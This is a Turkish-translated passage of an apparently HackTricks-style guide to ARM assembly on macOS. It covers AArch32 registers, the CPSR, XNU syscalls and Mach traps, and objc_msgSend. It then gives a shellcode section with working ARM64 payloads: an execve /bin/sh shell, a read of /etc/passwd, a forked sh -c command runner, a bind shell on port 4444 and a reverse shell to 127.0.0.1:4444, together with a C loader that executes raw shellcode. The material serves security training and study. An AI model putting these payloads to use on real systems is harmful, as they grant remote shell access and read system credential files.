Bu bit **interworking dallanma komutları** sırasında ayarlanır; ancak PC hedef yazmaç olarak ayarlandığında başka komutlarla da doğrudan ayarlanabilir. Örnek:

Başka bir örnek:

```armasm
_start:
.code 32                ; Begin using A32
    add r4, pc, #1      ; Here PC is already pointing to "mov r0, #0"
    bx r4               ; Swap to T32 mode: Jump to "mov r0, #0" + 1 (so T32)

.code 16:
    mov r0, #0
    mov r0, #8
```

### <span class="translation-source-anchor" id="registers"></span>Kayıtçılar

16 adet 32 bitlik kayıtçı (r0-r15) vardır. **r0 ile r14 arasındakiler** **her türlü işlemde** kullanılabilir; ancak bazıları genellikle ayrılmıştır:

- **`r15`**: Program sayacı (her zaman). Sonraki komutun adresini içerir. A32'de mevcut adres + 8, T32'de mevcut adres + 4.
- **`r11`**: Çerçeve işaretçisi
- **`r12`**: Yordam içi çağrı kayıtçısı
- **`r13`**: Yığın işaretçisi (yığının her zaman 16 bayt hizalı olduğunu unutmayın)
- **`r14`**: Bağlantı kayıtçısı

Ayrıca kayıtçılar **`banked registries`** yedeklenir. Bunlar, kayıtçı değerlerini depolayarak istisna işleme ve ayrıcalıklı işlemler sırasında her seferinde kayıtçıları elle kaydedip geri yükleme gereğini ortadan kaldıran **hızlı bağlam değişimine** olanak sağlayan alanlardır.\
Bu işlem, **istisnanın alındığı işlemci kipinin `CPSR` durumunu `SPSR` kayıtçısına kaydederek** gerçekleştirilir. İstisnadan dönüşte **`CPSR`** , **`SPSR`** kayıtçısından geri yüklenir.

### <span class="translation-source-anchor" id="cpsr---current-program-status-register"></span>CPSR - Geçerli Program Durum Kayıtçısı

AArch32'de CPSR, AArch64'teki **`PSTATE`** 'e benzer şekilde çalışır ve istisna alındığında daha sonra yürütmeyi sürdürmek üzere **`SPSR_ELx`** içine de kaydedilir:

<figure><img src="../../../images/image (1197).png" alt=""><figcaption></figcaption></figure>

Alanlar birkaç gruba ayrılır:

- Uygulama Program Durum Kayıtçısı (APSR): Aritmetik bayraklar; EL0'dan erişilebilir
- Yürütme Durumu Kayıtçıları: Süreç davranışı (işletim sistemi tarafından yönetilir).

#### <span class="translation-source-anchor" id="application-program-status-register-apsr"></span>Uygulama Program Durum Kayıtçısı (APSR)

- **`N`**, **`Z`**, **`C`**, **`V`** bayrakları (AArch64'teki gibi)
- **`Q`** bayrağı: Özel bir doyumlu aritmetik komutunun yürütülmesi sırasında **tamsayı doyumu oluştuğunda** 1 olarak ayarlanır. **`1`** olarak ayarlandıktan sonra, elle 0 yapılana kadar bu değerini korur. Ayrıca değerini örtük olarak denetleyen herhangi bir komut yoktur; elle okunarak denetlenmelidir.
- **`GE`** (Büyük veya eşit) bayrakları: "Paralel toplama" ve "paralel çıkarma" gibi SIMD (Tek Komut, Çoklu Veri) işlemlerinde kullanılır. Bu işlemler, tek bir komutta birden çok veri noktasının işlenmesini sağlar.

  Örneğin **`UADD8`** komutu, **dört bayt çiftini** (iki adet 32 bitlik işlenenden) paralel olarak toplar ve sonuçları 32 bitlik bir kayıtçıda saklar. Ardından bu sonuçlara göre **`APSR` içindeki `GE` bayraklarını ayarlar** . Her GE bayrağı, bayt eklemelerinden birine karşılık gelir ve o bayt çifti için yapılan toplamanın **taşma yapıp yapmadığını** belirtir.

  **`SEL`** yönergesi, koşullu işlemler gerçekleştirmek için bu GE bayraklarını kullanır.

#### <span class="translation-source-anchor" id="execution-state-registers"></span>Yürütme Durumu Kayıtları

- **`J`** ve **`T`** bitleri: **`J`** 0 olmalıdır ve **`T`** 0 ise A32 komut kümesi kullanılır; 1 ise T32 kullanılır.
- **IT Blok Durumu Kaydı** (`ITSTATE`): Bunlar 10–15 ve 25–26. bitlerdir. **`IT`** önekiyle başlayan bir gruptaki yönergelerin koşullarını saklarlar.
- **`E`** biti: **bayt sırasını** belirtir.
- **Mod ve İstisna Maskesi Bitleri** (0–4): Geçerli yürütme durumunu belirlerler. **5.** bit, programın 32 bit (1) mi yoksa 64 bit (0) mi çalıştığını belirtir. Diğer 4 bit, **şu anda kullanılan istisna modunu** belirtir (bir istisna oluştuğunda ve işlenirken). Ayarlanan değer, bu istisna işlenirken başka bir istisna tetiklenmesi durumunda **geçerli önceliği belirtir** .

<figure><img src="../../../images/image (1200).png" alt=""><figcaption></figcaption></figure>

- **`AIF`**: **`A`**, `I` ve `F` bitleri kullanılarak belirli istisnalar devre dışı bırakılabilir. **`A`** 1 ise **eşzamansız kesmeler** tetiklenir. **`I`** , harici donanımdan gelen **kesme isteklerine** (IRQ) yanıt verilmesini yapılandırır. F ise **hızlı kesme istekleriyle** (FIR) ilgilidir.

## macOS

### <span class="translation-source-anchor" id="bsd-syscalls"></span>BSD sistem çağrıları

[**syscalls.master**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master) dosyasına göz atın veya `cat /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/include/sys/syscall.h` komutunu çalıştırın. BSD sistem çağrılarında **x16 > 0** olur.

### <span class="translation-source-anchor" id="mach-traps"></span>Mach Tuzakları

[**syscall_sw.c**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/kern/syscall_sw.c.auto.html) dosyasındaki `mach_trap_table` tablosuna ve [**mach_traps.h**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/mach/mach_traps.h) dosyasındaki prototiplere göz atın. Mach tuzaklarının en büyük sayısı `MACH_TRAP_TABLE_COUNT` = 128'dir. Mach tuzaklarında **x16 < 0** olur; bu nedenle önceki listedeki numaraları **eksi işaretiyle** çağırmanız gerekir: **`_kernelrpc_mach_vm_allocate_trap`** için değer **`-10`**'dur.

Bu (ve BSD) sistem çağrılarının nasıl çağrıldığını bulmak için bir sökümleyicide **`libsystem_kernel.dylib`** dosyasını da inceleyebilirsiniz:

```bash
# macOS
dyldex -e libsystem_kernel.dylib /System/Volumes/Preboot/Cryptexes/OS/System/Library/dyld/dyld_shared_cache_arm64e

# iOS
dyldex -e libsystem_kernel.dylib /System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64
```

**Ida** ve **Ghidra** da yalnızca önbelleği sağlayarak önbellekteki **belirli dylib dosyalarını** kaynak koda dönüştürebilir.

> [!TIP]
> Bazen **`libsystem_kernel.dylib`** dosyasındaki **tersine derlenmiş** kodu incelemek, **kaynak kodu** incelemekten **daha** kolaydır; çünkü bazı sistem çağrılarının (BSD ve Mach) kodu betiklerle oluşturulur (kaynak koddaki yorumlara bakın), oysa dylib dosyasında gerçekte neyin çağrıldığını görebilirsiniz.

### <span class="translation-source-anchor" id="machdep-calls"></span>machdep çağrıları

XNU, makineye bağımlı adı verilen başka bir çağrı türünü destekler. Bu çağrıların numaraları mimariye bağlıdır; ne çağrıların ne de numaralarının sabit kalacağı garanti edilir.

### <span class="translation-source-anchor" id="comm-page"></span>comm sayfası

Bu, her kullanıcının işlem adres alanına eşlenen, çekirdeğin sahibi olduğu bir bellek sayfasıdır. Bu geçiş çok verimsiz olacağından, sık kullanılan çekirdek hizmetlerinde kullanıcı kipinden çekirdek alanına geçişi sistem çağrıları kullanmaktan daha hızlı hâle getirmeyi amaçlar.

Örneğin `gettimeofdate` çağrısı, `timeval` değerini doğrudan comm sayfasından okur.

### objc_msgSend

Bu işlev, bir mesajı Objective-C nesnesine gönderdiği için Objective-C ve Swift ikili dosyalarında yaygın olarak kullanılır.

Parametreler ([belgelerde daha fazla bilgi](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)):<sup>[[4]](#references)</sup>

- x0: self -> Örneğe işaretçi
- x1: op -> Yöntemin seçicisi
- x2... -> Çağrılan yöntemin diğer bağımsız değişkenleri

Bu nedenle, bu işleve dallanmadan önce bir kesme noktası koyarsanız, lldb'de neyin çağrıldığını kolayca bulabilirsiniz (bu örnekte nesne, bir komutu çalıştıracak `NSConcreteTask` nesnesini çağırıyor):

```bash
# Right in the line were objc_msgSend will be called
(lldb) po $x0
<NSConcreteTask: 0x1052308e0>

(lldb) x/s $x1
0x1736d3a6e: "launch"

(lldb) po [$x0 launchPath]
/bin/sh

(lldb) po [$x0 arguments]
<__NSArrayI 0x1736801e0>(
-c,
whoami
)
```

> [!TIP]
> Ortam değişkeni **`NSObjCMessageLoggingEnabled=1`** ayarlanarak, bu işlevin ne zaman çağrıldığını `/tmp/msgSends-pid` gibi bir dosyaya kaydetmek mümkündür.
>
> Ayrıca, **`OBJC_HELP=1`** ayarlayıp herhangi bir ikili dosyayı çağırarak, belirli Objc-C eylemleri gerçekleştiğinde bunları **kaydetmek** için kullanabileceğiniz başka ortam değişkenlerini görebilirsiniz.

Bu işlev çağrıldığında, belirtilen örneğin çağrılan yöntemini bulmak gerekir; bunun için farklı aramalar yapılır:

- İyimser önbellek araması yap:
  - Başarılıysa tamamla
- runtimeLock kilidini edin (okuma)
  - Eğer (realize && !cls->realized) sınıfı gerçekleştir
  - Eğer (initialize && !cls->initialized) sınıfı başlat
- Sınıfın kendi önbelleğinde ara:
  - Başarılıysa tamamla
- Sınıf yöntemleri listesinde ara:
  - Bulunursa önbelleği doldur ve tamamla
- Üst sınıfın önbelleğinde ara:
  - Başarılıysa tamamla
- Üst sınıfın yöntem listesini dene:
  - Bulunursa önbelleği doldur ve tamamla
- (Çözücü varsa) yöntem çözücüyü dene ve sınıf aramasından itibaren tekrarla
- Hâlâ buradaysa (= diğer tüm yöntemler başarısız olduysa) yönlendiriciyi dene

### <span class="translation-source-anchor" id="shellcodes"></span>Shellcode’lar

Derlemek için:

```bash
as -o shell.o shell.s
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib

# You could also use this
ld -o shell shell.o -syslibroot $(xcrun -sdk macosx --show-sdk-path) -lSystem
```

Baytları çıkarmak için:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done
```

Daha yeni macOS sürümleri için:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/fc0742e9ebaf67c6a50f4c38d59459596e0a6c5d/helper/extract.sh
for s in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n $s | awk '{for (i = 7; i > 0; i -= 2) {printf "\\x" substr($0, i, 2)}}'
done
```

<details>

<summary>Shellcode’u test etmek için C kodu</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### <span class="translation-source-anchor" id="shell"></span>Kabuk

[**Buradan**](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s) alınmış ve açıklanmıştır.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="with adr"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    ; We are going to build the string "/bin/sh" and place it on the stack.

    mov  x1, #0x622F  ; Move the lower half of "/bi" into x1. 0x62 = 'b', 0x2F = '/'.
    movk x1, #0x6E69, lsl #16 ; Move the next half of "/bin" into x1, shifted left by 16. 0x6E = 'n', 0x69 = 'i'.
    movk x1, #0x732F, lsl #32 ; Move the first half of "/sh" into x1, shifted left by 32. 0x73 = 's', 0x2F = '/'.
    movk x1, #0x68, lsl #48   ; Move the last part of "/sh" into x1, shifted left by 48. 0x68 = 'h'.

    str  x1, [sp, #-8] ; Store the value of x1 (the "/bin/sh" string) at the location `sp - 8`.

    ; Prepare arguments for the execve syscall.

    mov  x1, #8       ; Set x1 to 8.
    sub  x0, sp, x1   ; Subtract x1 (8) from the stack pointer (sp) and store the result in x0. This is the address of "/bin/sh" string on the stack.
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.

    ; Make the syscall.

    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

```

{{#endtab}}

{{#tab name="with adr for linux"}}

```armasm
; From https://8ksec.io/arm64-reversing-and-exploitation-part-5-writing-shellcode-8ksec-blogs/
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>cat ile oku

Bu örnek `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)` çağrısını yapar. `x1` yazmacı, iki dizgeye işaret eden göstergeleri içeren, null ile sonlandırılmış bağımsız değişken vektörünü gösterir.

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the execve syscall
    sub sp, sp, #48        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, cat_path
    str x0, [x1]           ; Store the address of "/bin/cat" as the first argument
    adr x0, passwd_path    ; Get the address of "/etc/passwd"
    str x0, [x1, #8]       ; Store the address of "/etc/passwd" as the second argument
    str xzr, [x1, #16]     ; Store NULL as the third argument (end of arguments)

    adr x0, cat_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


cat_path: .asciz "/bin/cat"
.align 2
passwd_path: .asciz "/etc/passwd"
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh-from-a-fork-so-the-main-process-is-not-killed"></span>Ana sürecin sonlandırılmaması için komutu fork ile oluşturulan bir alt süreçte sh kullanarak çağır

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the fork syscall
    mov x16, #2            ; Load the syscall number for fork (2) into x8
    svc 0                  ; Make the syscall
    cmp x1, #0             ; In macOS, if x1 == 0, it's parent process, https://opensource.apple.com/source/xnu/xnu-7195.81.3/libsyscall/custom/__fork.s.auto.html
    beq _loop              ; If not child process, loop

    ; Prepare the arguments for the execve syscall

    sub sp, sp, #64        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, sh_path
    str x0, [x1]           ; Store the address of "/bin/sh" as the first argument
    adr x0, sh_c_option    ; Get the address of "-c"
    str x0, [x1, #8]       ; Store the address of "-c" as the second argument
    adr x0, touch_command  ; Get the address of "touch /tmp/lalala"
    str x0, [x1, #16]      ; Store the address of "touch /tmp/lalala" as the third argument
    str xzr, [x1, #24]     ; Store NULL as the fourth argument (end of arguments)

    adr x0, sh_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


_exit:
    mov x16, #1            ; Load the syscall number for exit (1) into x8
    mov x0, #0             ; Set exit status code to 0
    svc 0                  ; Make the syscall

_loop: b _loop

sh_path: .asciz "/bin/sh"
.align 2
sh_c_option: .asciz "-c"
.align 2
touch_command: .asciz "touch /tmp/lalala"
```

#### <span class="translation-source-anchor" id="bind-shell"></span>Bağlanan kabuk

[https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s) kaynağından, **4444 numaralı bağlantı noktasında**<sup>[[2]](#references)</sup> bağlanan kabuk

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_bind:
    /*
     * bind(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 0.0.0.0 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #104
    svc  #0x1337

call_listen:
    // listen(s, 2)
    mvn  x0, x3
    lsr  x1, x2, #3
    mov  x16, #106
    svc  #0x1337

call_accept:
    // c = accept(s, 0, 0)
    mvn  x0, x3
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #30
    svc  #0x1337

    mvn  x3, x0
    lsr  x2, x16, #4
    lsl  x2, x2, #2

call_dup:
    // dup(c, 2) -> dup(c, 1) -> dup(c, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Ters kabuk

[https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s) kaynağından, **127.0.0.1:4444**<sup>[[3]](#references)</sup> adresine ters kabuk

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_connect:
    /*
     * connect(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 127.0.0.1 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    movk x1, #0x007F, lsl #32
    movk x1, #0x0100, lsl #48
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #98
    svc  #0x1337

    lsr  x2, x2, #2

call_dup:
    // dup(s, 2) -> dup(s, 1) -> dup(s, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [daem0nc0re/macOS_ARM64_Shellcode - shell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s)
- [2] [daem0nc0re/macOS_ARM64_Shellcode - bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s)
- [3] [daem0nc0re/macOS_ARM64_Shellcode - reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s)
- [4] [Apple Geliştirici - 712 Objc Mesaj Gönderimi](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)
- [5] [Arm - A profili mimarisi için Arm Mimari Referans Kılavuzu](https://developer.arm.com/documentation/ddi0487/latest)
- [6] [Apple Platform Security - İşletim sistemi bütünlüğü](https://support.apple.com/guide/security/sec8b776536b/web)

{{#include ../../../banners/hacktricks-training.md}}
